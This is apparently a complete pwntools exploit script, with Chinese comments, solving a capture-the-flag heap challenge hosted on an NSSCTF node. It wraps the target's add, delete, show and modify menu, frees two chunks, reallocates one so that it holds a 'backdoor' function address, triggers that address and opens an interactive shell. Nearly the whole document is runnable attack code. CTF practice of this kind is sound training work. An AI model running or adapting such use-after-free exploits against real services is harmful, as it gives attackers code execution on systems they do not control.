from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
# 新建一个终端列表
context.terminal = ['tmux', 'splitw', '-h']
p = remote('node4.anna.nssctf.cn', '20583')

def slog(name, address):
    # 打印成功信息
    p.success(name + "==>" + hex(address))

def debug():
    gdb.attach(p)

def add(size, name):
    p.sendlineafter(':', '1')
    p.sendlineafter(' :', str(size))
    p.sendlineafter(' :', name)

def delete(index):
    p.sendlineafter(':', '2')
    p.sendlineafter(' :', str(index))

def show(index):
    p.sendlineafter(':', '3')
    p.sendlineafter(' :', str(index))

def take(index, content):
    p.sendlineafter(':\n', '4')
    p.sendlineafter('modify :', str(index))
    p.sendafter('contenr\n', content)

# backdoor	.text	0000000000400B9C	0000001B	00000008		R	.	.	.	.	.	B	.	.	.
backdoor = 0x400BAA

add(0x10, 'hahhaa')
add(0x20, 'cccccc')

delete(0)
delete(1)

add(0x10, p64(backdoor))
show(0)

p.interactive()